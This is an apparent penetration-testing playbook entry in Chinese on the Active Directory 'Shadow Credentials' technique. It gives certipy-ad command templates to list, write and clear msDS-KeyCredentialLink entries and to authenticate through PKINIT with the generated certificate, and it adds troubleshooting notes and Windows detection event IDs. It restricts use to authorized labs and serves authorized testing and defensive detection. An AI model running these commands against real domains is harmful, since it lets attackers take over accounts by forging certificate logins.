# Shadow Credentials（R-IDN-17）

- 服务：Active Directory `msDS-KeyCredentialLink` 属性与 PKINIT 证书凭据验证 ｜ 端口：389/tcp、636/tcp、88/tcp ｜ 动作：读取目标账户密钥凭据、写入临时密钥凭据、用生成的证书认证、清理条目 ｜ 工具：`certipy-ad` ｜ 适用系统与版本：Kali GNU/Linux Rolling（Certipy v5.1.0，命令名 `certipy-ad`） ｜ 前提：仅限明确授权的 AD 靶场；当前账号对目标账户的 `msDS-KeyCredentialLink` 有写权限；DC 支持 PKINIT（通常为 Windows Server 2016+）；操作会产生证书与目录变更，必须记录设备 ID 和清理步骤 ｜ 占位符：`<DC_IP>`、`<DOMAIN>`、`<USER>`、`<PASSWORD>`、`<TARGET_ACCOUNT>`、`<PFX_FILE>`、`<DEVICE_ID>` ｜ 证据状态：文档核对

## 只读检查现有密钥凭据

`certipy-ad shadow list -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -account '<TARGET_ACCOUNT>' -dc-ip <DC_IP>`
条件：已获授权检查目标账户的 `msDS-KeyCredentialLink`，在执行写操作前建立基线时使用。
作用：列出目标对象的密钥凭据 ID 与设备信息；空结果表示当前没有条目或无权读取，记录基线后再决定是否进行授权测试。

`certipy-ad account read -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -user '<TARGET_ACCOUNT>' -dc-ip <DC_IP>`
条件：需要核对目标账户基本属性、权限或与 KeyCredentialLink 相关配置时使用。
作用：读取指定用户的目录属性；输出字段有限，若需完整属性可使用 `certipy-ad find` 或 LDAP 查询，并把结果按敏感目录数据保存。

## 写入凭据并获取证书

`certipy-ad shadow auto -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -account '<TARGET_ACCOUNT>' -dc-ip <DC_IP>`
条件：已确认授权范围、当前账号对目标对象有写权限且允许验证 Shadow Credentials 路径时使用。
作用：自动生成密钥对、写入临时 `msDS-KeyCredentialLink`、通过 PKINIT 申请证书并保存 PFX；成功输出中会包含 `<DEVICE_ID>` 与 PFX 路径，须保护私钥并登记清理。

`certipy-ad auth -pfx <PFX_FILE> -dc-ip <DC_IP>`
条件：`shadow auto` 生成 PFX 后，需要验证该证书能够以目标账户身份完成 Kerberos/LDAP 认证时使用。
作用：使用证书文件进行 PKINIT 认证；成功时得到 ccache 或目录访问会话，失败时检查 PKINIT 支持、证书有效期、账户状态与时间同步。

## 清理测试凭据

`certipy-ad shadow remove -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -account '<TARGET_ACCOUNT>' -device-id <DEVICE_ID> -dc-ip <DC_IP>`
条件：已记录写入的 `<DEVICE_ID>`，测试完成后需要移除单个临时条目时使用。
作用：从目标的 `msDS-KeyCredentialLink` 移除指定密钥凭据；执行后必须再次用 `shadow list` 核对，避免保留测试后门。

`certipy-ad shadow clear -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -account '<TARGET_ACCOUNT>' -dc-ip <DC_IP>`
条件：仅当授权测试确认目标是专用靶场对象且所有条目均为测试所写、需要一次性清理时使用。
作用：清空目标账户全部 KeyCredentialLink 条目；会删除合法密钥凭据，生产中不要使用，执行前必须确认没有业务密钥依赖。

`certipy-ad shadow list -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -account '<TARGET_ACCOUNT>' -dc-ip <DC_IP>`
条件：删除后复核清理结果时使用。
作用：确认 `<DEVICE_ID>` 已消失；若仍存在，检查删除权限、对象 DN、是否误用账户或写入了其他对象。

## 预期输出与失败分支

- `Insufficient access`、`LDAP access denied`：当前账号对 `msDS-KeyCredentialLink` 无写权限或对目标对象不可见；记录权限条件，不要在其他对象上盲目重试。
- `shadow auto` 生成成功但认证失败：检查域控是否支持 PKINIT、证书模板/CA 配置、系统时间与目标账户状态；Shadow Credentials 依赖 Kerberos PKINIT 与证书映射。
- `Could not find certificate...`、PFX 口令错误或证书过期：核对生成文件路径、PFX 口令（通过交互输入）和有效期；不要将 PFX 口令写入命令历史。
- `shadow remove` 后仍有条目：可能使用错误 `device-id`、目标账户写错或删除权限不足；用 `shadow list` 对比完整设备 ID，不要直接清空所有条目。
- `certipy-ad` 命令找不到：本机 Certipy v5.1.0 仅提供 `certipy-ad`；用 `certipy-ad --help` 查看 `shadow` 子命令。

## 对应检测观测

- 目录：4662（目标对象访问，需 SACL）、5136（`msDS-KeyCredentialLink` 属性写入/删除）、4741/4720（如同时创建账户）；关注非管理员对高价值账户的 KeyCredentialLink 写入。
- Kerberos：4768（PKINIT 预认证，关注 PreAuthType 与证书映射）、4769、4624/4625；短时间紧接目录写入后的证书认证是高风险链。
- 证书服务/CA：证书请求与颁发日志、异常模板或 UPN/SID 映射；若 CA 未记录，仍可通过 DC 的 Kerberos 与目录事件交叉发现。
- 主机：certipy 进程、临时 PFX/ccache 文件、外传或横向访问；建议使用 EDR 检测工具行为与临时证书文件落地。

## 来源与许可

- Certipy v5.1.0 `certipy-ad shadow -h`、`certipy-ad auth -h`、`certipy-ad account read -h` 输出（本机核对）；Microsoft Learn 的 `msDS-KeyCredentialLink`、PKINIT 与证书映射文档；公开 Shadow Credentials 研究（如 Whisker/Certipy 文档）。许可按上游仓库；仅限授权测试。
